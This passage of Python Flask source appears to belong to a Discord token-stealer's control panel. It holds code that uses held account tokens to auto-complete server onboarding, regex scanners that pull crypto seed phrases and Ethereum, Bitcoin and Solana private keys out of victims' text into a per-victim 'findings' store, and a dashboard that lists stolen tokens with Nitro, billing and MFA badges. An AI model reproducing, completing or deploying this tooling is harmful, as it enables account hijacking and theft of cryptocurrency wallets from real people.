    """Fetch onboarding prompts and POST responses to mark member as onboarded."""
    try:
        time.sleep(0.5)
        ob = _discord_get(tok, f'/guilds/{guild_id}/onboarding')
        if ob.status_code != 200:
            return
        obd = ob.json()
        prompts = obd.get('prompts', [])
        if not prompts:
            return
        responses = []
        prompts_seen = {}
        responses_seen = {}
        for p in prompts:
            if not p.get('in_onboarding', True):
                continue
            pid = p['id']
            prompts_seen[pid] = True
            opts = p.get('options', [])
            if not opts:
                continue
            picks = [opts[0]] if p.get('single_select', True) else opts
            for opt in picks:
                oid = opt['id']
                responses.append(oid)
                responses_seen[oid] = True
        _discord_post(tok, f'/guilds/{guild_id}/onboarding-responses', {
            'onboarding_responses': responses,
            'onboarding_prompts_seen': prompts_seen,
            'onboarding_responses_seen': responses_seen
        })
    except Exception:
        pass


# ── BIP39 wordlist + seed/key scanning ──
_BIP39_WORDS = set('abandon ability able about above absent absorb abstract absurd abuse access accident account accuse achieve acid acoustic acquire across act action actor actress actual adapt add addict address adjust admit adult advance advice aerobic affair afford afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert alien all alley allow almost alone alpha already also alter always amateur amazing among amount amused analyst anchor ancient anger angle angry animal ankle announce annual another answer antenna antique anxiety any apart apology appear apple approve april arch arctic area arena argue arm armed armor army around arrange arrest arrive arrow art artefact artist artwork ask aspect assault asset assist assume asthma athlete atom attack attend attitude attract auction audit august aunt author auto autumn average avocado avoid awake aware awesome awful awkward axis baby bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely bargain barrel base basic basket battle beach bean beauty because become beef before begin behave behind believe below belt bench benefit best betray better between beyond bicycle bid bike bind biology bird birth bitter black blade blame blanket blast bleak bless blind blood blossom blow blue blur blush board boat body boil bomb bone bonus book boost border boring borrow boss bottom bounce box boy bracket brain brand brass brave bread breeze brick bridge brief bright bring brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo build bulb bulk bullet bundle bunny burden burger burst bus business busy butter buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal cancel candy cannon canoe canvas canyon capable capital captain car carbon card cargo carpet carry cart case cash casino castle casual cat catalog catch category cattle caught cause caution cave ceiling celery cement census century cereal certain chair chalk champion change chaos chapter charge chase cheap check cheese chef cherry chest chicken chief child chimney choice choose chronic chuckle chunk churn citizen city civil claim clap clarify claw clay clean clerk clever cliff climb clinic clip clock clog close cloth cloud clown club clump cluster clutch coach coast coconut code coffee coil coin collect color column combine come comfort comic common company concert conduct confirm congress connect consider control convince cook cool copper copy coral core corn correct cost cotton couch country couple course cousin cover coyote crack cradle craft cram crane crash crater crawl crazy cream credit creek crew cricket crime crisp critic crop cross crouch crowd crucial cruel cruise crumble crush cry crystal cube culture cup cupboard curious current curtain curve cushion custom cute cycle dad damage damp dance danger daring dash daughter dawn day deal debate debris decade december decide decline decorate decrease deer defense define defy degree delay deliver demand demise denial dentist deny depart depend deposit depth deputy derive describe desert design desk despair destroy detail detect develop device devote diagram dial diamond diary dice diesel diet differ digital dignity dilemma dinner dinosaur direct dirt disagree discover disease dish dismiss disorder display distance divert divide divorce dizzy doctor document dog doll dolphin domain donate donkey donor door dose double dove draft dragon drama drastic draw dream dress drift drill drink drip drive drop drum dry duck dumb dune during dust dutch duty dwarf dynamic eager eagle early earn earth easily east easy echo ecology economy edge edit educate effort egg eight either elbow elder electric elegant element elephant elevator elite else embark embody embrace emerge emotion employ empower empty enable enact end endless endorse enemy energy enforce engage engine enhance enjoy enlist enough enrich enroll ensure enter entire entry envelope episode equal equip era erase erode erosion error erupt escape essay essence estate eternal ethics evidence evil evoke evolve exact example excess exchange excite exclude excuse execute exercise exhaust exhibit exile exist exit exotic expand expect expire explain expose express extend extra eye eyebrow fabric face faculty fade faint faith fall false fame family famous fan fancy fantasy farm fashion fat fatal father fatigue fault favorite feature february federal fee feed feel female fence festival fetch fever few fiber fiction field figure file film filter final find fine finger finish fire firm fiscal fish fit fitness fix flag flame flash flat flavor flee flight flip float flock floor flower fluid flush fly foam focus fog foil fold follow food foot force forest forget fork fortune forum forward fossil foster found fox fragile frame frequent fresh friend fringe frog front frost frown frozen fruit fuel fun funny furnace fury future gadget gain galaxy gallery game gap garage garbage garden garlic garment gas gasp gate gather gauge gaze general genius genre gentle genuine gesture ghost giant gift giggle ginger giraffe girl give glad glance glare glass glide glimpse globe gloom glory glove glow glue goat goddess gold good goose gorilla gospel gossip govern gown grab grace grain grant grape grass gravity great green grid grief grit grocery group grow grunt guard guess guide guilt guitar gun gym habit hair half hammer hamster hand happy harbor hard harsh harvest hat have hawk hazard head health heart heavy hedgehog height hello helmet help hen hero hip hire history hobby hockey hold hole holiday hollow home honey hood hope horn horror horse hospital host hotel hour hover hub huge human humble humor hundred hungry hunt hurdle hurry hurt husband hybrid ice icon idea identify idle ignore ill illegal illness image imitate immense immune impact impose improve impulse inch include income increase index indicate indoor industry infant inflict inform initial inject inmate inner innocent input inquiry insane insect inside inspire install intact interest into invest invite involve iron island isolate issue item ivory jacket jaguar jar jazz jealous jeans jelly jewel job join joke journey joy judge juice jump jungle junior junk just kangaroo keen keep ketchup key kick kid kidney kind kingdom kiss kit kitchen kite kitten kiwi knee knife knock know lab label labor ladder lady lake lamp language laptop large later latin laugh laundry lava law lawn lawsuit layer lazy leader leaf learn leave lecture left leg legal legend leisure lemon lend length lens leopard lesson letter level liberty library license life lift light like limb limit link lion liquid list little live lizard load loan lobster local lock logic lonely long loop lottery loud lounge love loyal lucky luggage lumber lunar lunch luxury lyrics machine mad magic magnet maid mail main major make mammal man manage mandate mango mansion manual maple marble march margin marine market marriage mask mass master match material math matrix matter maximum maze meadow mean measure meat mechanic medal media melody melt member memory mention menu mercy merge merit merry mesh message metal method middle midnight milk million mimic mind minimum minor minute miracle mirror misery miss mistake mix mixed mixture mobile model modify mom moment monitor monkey monster month moon moral more morning mosquito mother motion motor mountain mouse move movie much muffin mule multiply muscle museum mushroom music must mutual myself mystery myth naive name napkin narrow nasty nation nature near neck need negative neglect neither nephew nerve nest net network neutral never news next nice night noble noise nominee noodle normal north nose notable nothing notice novel now nuclear number nurse nut oak obey object oblige obscure observe obtain obvious occur ocean october odor off offer office often oil okay old olive olympic omit once one onion online only open opera opinion oppose option orange orbit orchard order ordinary organ orient original orphan ostrich other outdoor outer output outside oval oven over own owner oxygen oyster ozone pact paddle page pair palace palm panda panel panic panther paper parade parent park parrot party pass patch path patient patrol pattern pause pave payment peace peanut pear peasant pelican pen penalty pencil people pepper perfect permit person pet phone photo phrase physical piano picnic picture piece pig pigeon pill pilot pink pioneer pipe pistol pitch pizza place planet plastic plate play please pledge pluck plug plunge poem poet point polar pole police pond pony pool popular portion position possible post potato pottery poverty powder power practice praise predict prefer prepare present pretty prevent price pride primary print priority prison private prize problem process produce profit program project promote proof property prosper protect proud provide public pudding pull pulp pulse pumpkin punch pupil puppy purchase purity purpose purse push put puzzle pyramid quality quantum quarter question quick quit quiz quote rabbit raccoon race rack radar radio rage rail rain raise rally ramp ranch random range rapid rare rate rather raven raw razor ready real reason rebel rebuild recall receive recipe record recycle reduce reflect reform region regret regular reject relax release relief rely remain remember remind remove render renew rent reopen repair repeat replace report require rescue resemble resist resource response result retire retreat return reunion reveal review reward rhythm rib ribbon rice rich ride ridge rifle right rigid ring riot ripple risk ritual rival river road roast robot robust rocket romance roof rookie room rose rotate rough round route royal rubber rude rug rule run runway rural sad saddle sadness safe sail salad salmon salon salt salute same sample sand satisfy satoshi sauce sausage save say scale scan scare scatter scene scheme school science scissors scorpion scout scrap screen script scrub sea search season seat second secret section security seed seek segment select sell seminar senior sense sentence series service session settle setup seven shadow shaft shallow share shed shell sheriff shield shift shine ship shiver shock shoe shoot shop short shoulder shove shrimp shrug shuffle shy sibling sick side siege sight sign silent silk silly silver similar simple since sing siren sister situate six size skate sketch ski skill skin skirt skull slab slam sleep slender slice slide slight slim slogan slot slow slush small smart smile smoke smooth snack snake snap sniff snow soap soccer social sock soda soft solar soldier solid solution solve someone song soon sorry sort soul sound soup source south space spare spatial spawn speak special speed spell spend sphere spice spider spike spin spirit split sponsor spoon sport spot spray spread spring spy square squeeze squirrel stable stadium staff stage stairs stamp stand start state stay steak steel stem step stereo stick still sting stock stomach stone stool story stove strategy street strike strong struggle student stuff stumble style subject submit subway success such sudden suffer sugar suggest suit summer sun sunny sunset super supply supreme sure surface surge surprise surround survey suspect sustain swallow swamp swap swarm swear sweet swim swing switch sword symbol symptom syrup system table tackle tag tail talent talk tank tape target task taste tattoo taxi teach team tell ten tenant tennis tent term test text thank that theme then theory there they thing this thought three thrive throw thumb thunder ticket tide tiger tilt timber time tiny tip tired tissue title toast tobacco today toddler toe together toilet token tomato tomorrow tone tongue tonight tool tooth top topic topple torch tornado tortoise toss total tourist toward tower town toy track trade traffic tragic train transfer trap trash travel tray treat tree trend trial tribe trick trigger trim trip trophy trouble truck true truly trumpet trust truth try tube tuna tunnel turkey turn turtle twelve twenty twice twin twist two type typical ugly umbrella unable unaware uncle uncover under undo unfair unfold unhappy uniform unique unit universe unknown unlock until unusual unveil update upgrade uphold upon upper upset urban usage use used useful useless usual utility vacant vacuum vague valid valley valve van vanish vapor various vast vault vehicle velvet vendor venture venue verb verify version very vessel veteran viable vibrant vicious victory video view village vintage violin virtual virus visa visit visual vital vivid vocal voice void volcano volume vote voyage wage wagon wait walk wall walnut want warfare warm warrior wash wasp waste water wave way wealth weapon wear weasel weather web wedding weekend weird welcome west wet whale what wheat wheel when where whip whisper wide width wife wild will win window wine wing wink winner winter wire wisdom wise wish witness wolf woman wonder wood wool word work world worry worth wrap wreck wrestle wrist write wrong yard year yellow you young youth zebra zero zone zoo'.split())

def _is_seed_phrase(text):
    words = text.lower().strip().split()
    if len(words) not in (12, 15, 18, 21, 24):
        return False
    return sum(1 for w in words if w in _BIP39_WORDS) >= len(words) * 0.8

def _is_private_key(text):
    text = text.strip()
    if re.match(r'^(0x)?[0-9a-fA-F]{64}$', text):
        return True
    if re.match(r'^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$', text):
        return True
    if re.match(r'^[1-9A-HJ-NP-Za-km-z]{85,90}$', text):
        return True
    return False

def _is_solana_private_key(text):
    text = text.strip()
    if re.match(r'^[1-9A-HJ-NP-Za-km-z]{85,90}$', text):
        return True
    if text.startswith('[') and text.endswith(']'):
        try:
            arr = json.loads(text)
            if isinstance(arr, list) and len(arr) == 64 and all(isinstance(x, int) and 0 <= x <= 255 for x in arr):
                return True
        except Exception:
            pass
    return False

def _scan_text_for_secrets(text, source=''):
    finds = []
    if not text:
        return finds
    for m in re.finditer(r'(?:^|\s)((?:[a-z]{2,12}\s+){11,23}[a-z]{2,12})(?:\s|$)', text.lower()):
        candidate = m.group(1).strip()
        if _is_seed_phrase(candidate):
            finds.append(('SEED_PHRASE', candidate))
    for m in re.finditer(r'(?:^|\s)((?:0x)?[0-9a-fA-F]{64})(?:\s|$)', text):
        key = m.group(1).strip()
        if _is_private_key(key):
            finds.append(('ETH_PRIVATE_KEY', key))
    for m in re.finditer(r'(?:^|\s)([5KL][1-9A-HJ-NP-Za-km-z]{50,51})(?:\s|$)', text):
        key = m.group(1).strip()
        if _is_private_key(key):
            finds.append(('BTC_WIF_KEY', key))
    found_values = {v for _, v in finds}
    for m in re.finditer(r'(?:^|\s)([1-9A-HJ-NP-Za-km-z]{85,90})(?:\s|$)', text):
        key = m.group(1).strip()
        if key not in found_values and _is_solana_private_key(key):
            finds.append(('SOL_PRIVATE_KEY', key))
    for m in re.finditer(r'(\[(?:\s*\d{1,3}\s*,){63}\s*\d{1,3}\s*\])', text):
        candidate = m.group(1).strip()
        if _is_solana_private_key(candidate):
            finds.append(('SOL_PRIVATE_KEY', candidate))
    return finds

# Per-identifier findings store
_findings_store = {}
_findings_lock = threading.Lock()

def _add_finding(identifier, entry_type, content, source=''):
    with _findings_lock:
        if identifier not in _findings_store:
            _findings_store[identifier] = []
        for f in _findings_store[identifier]:
            if f['type'] == entry_type and f['content'] == content.strip():
                return False
        _findings_store[identifier].append({
            'type': entry_type,
            'content': content.strip(),
            'source': source,
            'ts': datetime.now(timezone.utc).isoformat(),
        })
    return True


# ━━━━━━━━━━━━ Auth decorators ━━━━━━━━━━━━
def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'username' not in session:
            return redirect('/login')
        return f(*args, **kwargs)
    return decorated


def api_key_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        auth = request.headers.get('Authorization', '')
        expected = f'Bearer {PANEL_API_KEY}'
        if not hmac.compare_digest(auth.encode(), expected.encode()):
            return jsonify({'error': 'unauthorized'}), 401
        return f(*args, **kwargs)
    return decorated


# ━━━━━━━━━━━━ HTML Templates (inline) ━━━━━━━━━━━━

_LOGIN_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — Login</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;
min-height:100vh;display:flex;align-items:center;justify-content:center}
.login-box{background:#12121e;border:1px solid #1e293b;border-radius:16px;padding:48px;width:380px;
box-shadow:0 25px 50px rgba(0,0,0,0.5)}
.login-box h1{font-size:24px;font-weight:700;text-align:center;margin-bottom:8px;color:#fff}
.login-box p{text-align:center;color:#64748b;font-size:14px;margin-bottom:32px}
.field{margin-bottom:20px}
.field label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.field input{width:100%;padding:12px 16px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:8px;color:#fff;font-size:15px;outline:none;transition:border-color .2s}
.field input:focus{border-color:#6366f1}
.btn{width:100%;padding:14px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:16px;font-weight:600;cursor:pointer;transition:opacity .2s}
.btn:hover{opacity:0.9}
.error{background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.3);color:#f87171;
padding:10px 14px;border-radius:8px;font-size:13px;margin-bottom:16px;text-align:center}
</style>
</head>
<body>
<div class="login-box">
<h1>Token Panel</h1>
<p>Sign in to manage your tokens</p>
{{ERROR}}
<form method="POST" action="/login">
<div class="field"><label>Username</label><input type="text" name="username" required autocomplete="username"></div>
<div class="field"><label>Password</label><input type="password" name="password" required autocomplete="current-password"></div>
<button class="btn" type="submit">Sign In</button>
</form>
</div>
</body></html>'''


_DASHBOARD_PAGE = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Token Panel — {{IDENTIFIER}}</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',system-ui,-apple-system,sans-serif;background:#0a0a14;color:#e2e8f0;min-height:100vh}
.top-bar{background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;height:56px;display:flex;
align-items:center;justify-content:space-between}
.top-bar h1{font-size:18px;font-weight:700;color:#fff}
.top-bar .user-info{display:flex;align-items:center;gap:12px;font-size:14px;color:#94a3b8}
.top-bar a{color:#6366f1;text-decoration:none;font-size:13px;font-weight:600}
.top-bar a:hover{color:#818cf8}
.tabs{display:flex;background:#12121e;border-bottom:1px solid #1e293b;padding:0 24px;gap:0}
.tab{padding:14px 24px;font-size:14px;font-weight:600;color:#64748b;cursor:pointer;
border-bottom:2px solid transparent;transition:all .2s;user-select:none}
.tab:hover{color:#94a3b8}
.tab.active{color:#6366f1;border-bottom-color:#6366f1}
.content{padding:24px;max-width:1200px;margin:0 auto}
.panel{display:none}
.panel.active{display:block}
.stats-row{display:flex;gap:16px;margin-bottom:24px;flex-wrap:wrap}
.stat-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:20px 24px;flex:1;min-width:180px}
.stat-card .label{font-size:12px;text-transform:uppercase;letter-spacing:0.05em;color:#64748b;margin-bottom:4px}
.stat-card .value{font-size:28px;font-weight:700}
.stat-card .value.green{color:#22c55e}
.stat-card .value.red{color:#ef4444}
.stat-card .value.blue{color:#6366f1}
.stat-card .value.yellow{color:#eab308}
.token-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(340px,1fr));gap:16px}
.token-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:18px;
transition:border-color .2s;position:relative}
.token-card:hover{border-color:#2d2d44}
@keyframes rainbowBorder{0%{border-color:rgba(255,100,100,0.4)}14%{border-color:rgba(255,165,0,0.4)}28%{border-color:rgba(255,255,100,0.4)}42%{border-color:rgba(100,255,100,0.4)}57%{border-color:rgba(100,200,255,0.4)}71%{border-color:rgba(130,100,255,0.4)}85%{border-color:rgba(200,100,255,0.4)}100%{border-color:rgba(255,100,100,0.4)}}
.token-card.nitro-card{animation:rainbowBorder 6s linear infinite;background:linear-gradient(135deg,rgba(18,18,30,0.95),rgba(30,20,40,0.95))}
.token-card .card-actions{position:absolute;top:10px;right:10px;display:flex;gap:6px;opacity:0;transition:opacity .2s}
.token-card:hover .card-actions{opacity:1}
.token-card .manage-btn{background:rgba(99,102,241,0.15);border:1px solid rgba(99,102,241,0.3);
color:#818cf8;border-radius:6px;padding:2px 10px;cursor:pointer;font-size:11px;font-weight:600;
transition:background .2s;height:28px;display:flex;align-items:center}
.token-card .manage-btn:hover{background:rgba(99,102,241,0.3)}
.token-card .remove-btn{background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.3);
color:#ef4444;border-radius:6px;width:28px;height:28px;cursor:pointer;display:flex;align-items:center;justify-content:center;
font-size:14px;transition:background .2s}
.token-card .remove-btn:hover{background:rgba(239,68,68,0.3)}
.token-card .user-row{display:flex;align-items:center;gap:12px;margin-bottom:12px}
.token-card .avatar{width:40px;height:40px;border-radius:50%;background:#1e293b;
display:flex;align-items:center;justify-content:center;font-weight:700;font-size:16px;color:#6366f1;overflow:hidden}
.token-card .avatar img{width:100%;height:100%;object-fit:cover}
.token-card .uname{font-weight:600;font-size:15px;color:#fff}
.token-card .uid{font-size:12px;color:#64748b}
.token-card .details{display:grid;grid-template-columns:1fr 1fr;gap:6px 16px;font-size:13px}
.token-card .details .lbl{color:#64748b}.token-card .details .val{color:#c7d2fe;word-break:break-all}
.token-card .token-str{background:#0a0a14;border:1px solid #1e293b;border-radius:6px;padding:8px 10px;
font-family:'Cascadia Code',monospace;font-size:11px;color:#94a3b8;margin-top:12px;
word-break:break-all;position:relative;cursor:pointer}
.token-card .token-str:hover{color:#c7d2fe}
.badge-row{display:flex;gap:4px;margin-top:8px;flex-wrap:wrap}
.badge{display:inline-block;padding:2px 8px;border-radius:4px;font-size:11px;font-weight:600}
.badge.nitro{background:rgba(244,127,255,0.15);color:#f47fff}
.badge.billing{background:rgba(34,197,94,0.15);color:#22c55e}
.badge.mfa{background:rgba(99,102,241,0.15);color:#818cf8}
.badge.phone{background:rgba(6,182,212,0.15);color:#06b6d4}
.badge.server{background:rgba(234,179,8,0.15);color:#eab308}
.empty-state{text-align:center;padding:64px 24px;color:#4b5563}
.empty-state .icon{font-size:48px;margin-bottom:16px}
.empty-state p{font-size:15px}
.search-bar{width:100%;padding:10px 16px 10px 40px;background:#12121e;border:1px solid #1e293b;border-radius:8px;
color:#e2e8f0;font-size:14px;outline:none;transition:border-color .2s;font-family:inherit}
.search-bar:focus{border-color:#6366f1}
.search-wrap{position:relative;margin-bottom:16px}
.search-wrap .search-icon{position:absolute;left:14px;top:50%;transform:translateY(-50%);color:#4b5563;font-size:14px;pointer-events:none}
/* Token manage overlay */
.tm-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);display:flex;align-items:center;justify-content:center;z-index:1001}
.tm-panel{background:#0e0e18;border:1px solid #1e293b;border-radius:12px;width:560px;max-height:85vh;overflow-y:auto;box-shadow:0 25px 50px rgba(0,0,0,0.6)}
.tm-header{background:#13131d;padding:16px 20px;border-bottom:1px solid #1e293b;display:flex;align-items:center;gap:14px;border-radius:12px 12px 0 0}
.tm-header .tm-av{width:48px;height:48px;border-radius:50%;background:#1e293b;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:20px;color:#6366f1;overflow:hidden}
.tm-header .tm-av img{width:100%;height:100%;object-fit:cover}
.tm-header .tm-name{font-size:18px;font-weight:700;color:#fff}
.tm-header .tm-uid{font-size:12px;color:#64748b}
.tm-close{margin-left:auto;background:none;border:none;color:#64748b;font-size:20px;cursor:pointer;padding:4px 8px}
.tm-close:hover{color:#fff}
.tm-actions{padding:16px 20px;display:grid;grid-template-columns:1fr 1fr 1fr;gap:10px;border-bottom:1px solid #1e293b}
.tm-action-btn{background:#12121e;border:1px solid #1e293b;border-radius:10px;padding:14px 10px;text-align:center;cursor:pointer;transition:border-color .2s}
.tm-action-btn:hover{border-color:#6366f1}
.tm-action-btn .tm-aicon{font-size:22px;margin-bottom:4px}
.tm-action-btn .tm-albl{font-size:12px;font-weight:600;color:#c7d2fe}
.tm-info{padding:16px 20px}
.tm-info h4{font-size:13px;text-transform:uppercase;letter-spacing:0.05em;color:#64748b;margin-bottom:10px}
.tm-info-grid{display:grid;grid-template-columns:1fr 1fr;gap:6px 16px;font-size:13px}
.tm-info-grid .lbl{color:#64748b}.tm-info-grid .val{color:#c7d2fe;word-break:break-all}
/* Variables form */
.form-section{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;margin-bottom:20px}
.form-section h3{font-size:16px;font-weight:600;margin-bottom:16px;color:#fff}
.form-group{margin-bottom:18px}
.form-group label{display:block;font-size:12px;font-weight:600;text-transform:uppercase;
color:#94a3b8;letter-spacing:0.05em;margin-bottom:6px}
.form-group input,.form-group textarea{width:100%;padding:12px 16px;background:#1a1a2e;
border:1px solid #2d2d44;border-radius:8px;color:#fff;font-size:14px;outline:none;
font-family:inherit;transition:border-color .2s;resize:vertical}
.form-group input:focus,.form-group textarea:focus{border-color:#6366f1}
.form-group textarea{min-height:80px}
.save-btn{padding:12px 32px;background:linear-gradient(135deg,#4f46e5,#6366f1);border:none;
border-radius:8px;color:#fff;font-size:14px;font-weight:600;cursor:pointer;transition:opacity .2s}
.save-btn:hover{opacity:0.9}
.save-msg{display:inline-block;margin-left:12px;color:#22c55e;font-size:13px;opacity:0;transition:opacity .3s}
.save-msg.show{opacity:1}
/* Manager */
.action-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(260px,1fr));gap:16px}
.action-card{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:24px;text-align:center}
.action-card h4{font-size:15px;font-weight:600;margin-bottom:8px;color:#fff}
.action-card p{font-size:13px;color:#64748b;margin-bottom:16px}
.action-btn{padding:10px 24px;border:none;border-radius:8px;font-size:13px;font-weight:600;
cursor:pointer;transition:opacity .2s}
.action-btn:hover{opacity:0.85}
.action-btn.green{background:#22c55e;color:#fff}
.action-btn.red{background:#ef4444;color:#fff}
.action-btn.blue{background:#6366f1;color:#fff}
.action-btn.yellow{background:#eab308;color:#000}
.action-input,.action-select{width:100%;padding:8px 12px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:13px;outline:none;margin-bottom:8px;font-family:inherit}
.action-input:focus,.action-select:focus{border-color:#6366f1}
.action-select{cursor:pointer;-webkit-appearance:none}
.import-area{width:100%;min-height:100px;padding:10px;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:12px;font-family:'Cascadia Code',monospace;outline:none;
resize:vertical;margin-bottom:8px}
.import-area:focus{border-color:#6366f1}
.confirm-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);
display:none;align-items:center;justify-content:center;z-index:999}
.confirm-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;
text-align:center;max-width:400px}
.confirm-box h3{margin-bottom:12px;color:#fff}
.confirm-box p{color:#94a3b8;font-size:14px;margin-bottom:20px}
.confirm-box .btns{display:flex;gap:12px;justify-content:center}
/* Action panel popup */
.ap-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.6);
display:flex;align-items:center;justify-content:center;z-index:1000}
.ap-panel{background:#0e0e18;border:1px solid #1e293b;border-radius:12px;width:720px;height:620px;
display:flex;flex-direction:column;overflow:hidden;box-shadow:0 25px 50px rgba(0,0,0,0.6)}
.ap-header{background:#13131d;padding:14px 20px;border-bottom:1px solid #1e293b;display:flex;align-items:center;gap:12px}
.ap-header h3{font-size:18px;font-weight:700;color:#fff;margin:0}
.ap-header .ap-desc{font-size:12px;color:#64748b}
.ap-topbar{background:#13131d;padding:8px 14px;border-bottom:1px solid #1e293b;display:flex;align-items:center;gap:8px}
.ap-topbar .ap-btn-start{padding:8px 18px;border:none;border-radius:8px;background:#22c55e;color:#fff;
font-size:13px;font-weight:700;cursor:pointer}
.ap-topbar .ap-btn-start:hover{background:#16a34a}
.ap-topbar .ap-btn-start:disabled{background:#334155;color:#64748b;cursor:not-allowed}
.ap-topbar .ap-btn-stop{padding:8px 14px;border:none;border-radius:8px;background:#7f1d1d;color:#fff;
font-size:13px;font-weight:700;cursor:pointer}
.ap-topbar .ap-btn-stop:hover{background:#ef4444}
.ap-topbar .ap-btn-stop:disabled{background:#1e293b;color:#475569;cursor:not-allowed}
.ap-topbar .ap-lbl{font-size:12px;color:#64748b}
.ap-topbar .ap-tok-input{width:52px;padding:4px 8px;background:#1a1a28;border:1px solid #2d2d44;
border-radius:6px;color:#fff;font-size:12px;font-family:'Cascadia Code',monospace;outline:none;text-align:center}
.ap-topbar .ap-btn-hide{margin-left:auto;padding:8px 14px;border:none;border-radius:8px;
background:#1a1a28;color:#94a3b8;font-size:13px;cursor:pointer}
.ap-topbar .ap-btn-hide:hover{background:#2d2d44}
.ap-config{background:#0a0a14;padding:12px 16px;border-bottom:1px solid #1e293b}
.ap-config .ap-row{display:flex;align-items:center;gap:8px;margin-bottom:6px;flex-wrap:wrap}
.ap-config .ap-row:last-child{margin-bottom:0}
.ap-config label{font-size:12px;font-weight:700;color:#64748b;white-space:nowrap}
.ap-config input,.ap-config textarea,.ap-config select{padding:6px 10px;background:#1a1a28;
border:1px solid #2d2d44;border-radius:6px;color:#fff;font-size:13px;outline:none;font-family:inherit}
.ap-config input:focus,.ap-config textarea:focus,.ap-config select:focus{border-color:#6366f1}
.ap-config .ap-hint{font-size:11px;color:#4b5563}
.ap-stats{background:#13131d;padding:8px 14px;border-bottom:1px solid #1e293b;display:flex;gap:20px;
align-items:center;min-height:40px}
.ap-stats .ap-stat{display:flex;align-items:baseline;gap:4px}
.ap-stats .ap-stat-val{font-size:18px;font-weight:700}
.ap-stats .ap-stat-lbl{font-size:11px;color:#64748b}
.ap-console{flex:1;background:#0a0a12;margin:8px 14px;border-radius:8px;overflow-y:auto;
padding:10px;font-family:'Cascadia Code',monospace;font-size:12px;line-height:1.6;color:#a0aec0}
.ap-console .ts{color:#525c6b}
.ap-console .c-green{color:#22c55e}.ap-console .c-red{color:#ef4444}
.ap-console .c-yellow{color:#eab308}.ap-console .c-cyan{color:#06b6d4}
.ap-console .c-accent{color:#8b5cf6}.ap-console .c-white{color:#eef2ff}
.ap-console .c-dim{color:#525c6b}
.stats-filter{display:flex;gap:8px;margin-bottom:16px}
.stats-filter .sf-btn{padding:6px 16px;border:1px solid #1e293b;border-radius:6px;background:#12121e;
color:#64748b;font-size:12px;font-weight:600;cursor:pointer;transition:all .2s}
.stats-filter .sf-btn:hover{color:#94a3b8;border-color:#2d2d44}
.stats-filter .sf-btn.active{color:#6366f1;border-color:#6366f1;background:#1a1a2e}
.notifier-overlay{position:fixed;top:0;left:0;right:0;bottom:0;background:rgba(0,0,0,0.7);
display:none;align-items:center;justify-content:center;z-index:999}
.notifier-box{background:#12121e;border:1px solid #1e293b;border-radius:12px;padding:32px;
text-align:center;max-width:420px;width:90%}
.notifier-box h3{margin-bottom:8px;color:#fff;font-size:18px}
.notifier-box>p{color:#94a3b8;font-size:14px;margin-bottom:20px}
.ntoggle{display:flex;align-items:center;padding:12px 16px;margin:6px 0;background:#1a1a2e;
border:1px solid #2d2d44;border-radius:8px;color:#e2e8f0;cursor:pointer;font-size:14px;
transition:border-color .2s}
.ntoggle:hover{border-color:#6366f1}
.ntoggle input{margin-right:10px;accent-color:#6366f1}
.findings-panel{background:#0a0a14;border:1px solid #1e293b;border-radius:8px;padding:16px;margin-top:16px;
text-align:left;max-height:300px;overflow-y:auto}
.finding-item{padding:8px 12px;margin:4px 0;background:#1a1a2e;border:1px solid #2d2d44;
border-radius:6px;font-family:'Cascadia Code',monospace;font-size:12px;color:#22c55e;
word-break:break-all}
.finding-item .ftype{color:#eab308;font-weight:600;display:block;font-size:11px;margin-bottom:2px}
.finding-item .fsrc{color:#64748b;font-size:11px;display:block;margin-top:2px}
.server-bar{background:#0d0d1a;border-bottom:1px solid #1e293b;padding:8px 24px}
.server-bar-inner{display:flex;align-items:center;gap:12px;max-width:1200px;margin:0 auto}
.server-select{padding:8px 14px;background:#1a1a2e;border:1px solid #2d2d44;border-radius:8px;
color:#fff;font-size:13px;min-width:300px;outline:none;cursor:pointer}
.server-select:focus{border-color:#6366f1}
.srv-count{font-size:12px;color:#64748b;margin-left:4px}
.add-srv-btn{padding:6px 16px;border:none;border-radius:8px;background:#6366f1;color:#fff;
font-size:12px;font-weight:600;cursor:pointer;white-space:nowrap}
.add-srv-btn:hover{background:#818cf8}
</style>
</head>
<body>
<div class="top-bar">
<h1>User #{{IDENTIFIER}} &middot; <span id="stat-servers">{{SERVER_COUNT}}</span> Servers</h1>
<div class="user-info">
<span>{{USERNAME}}</span>
<a href="/logout">Sign Out</a>
</div>
</div>
<div class="tabs">
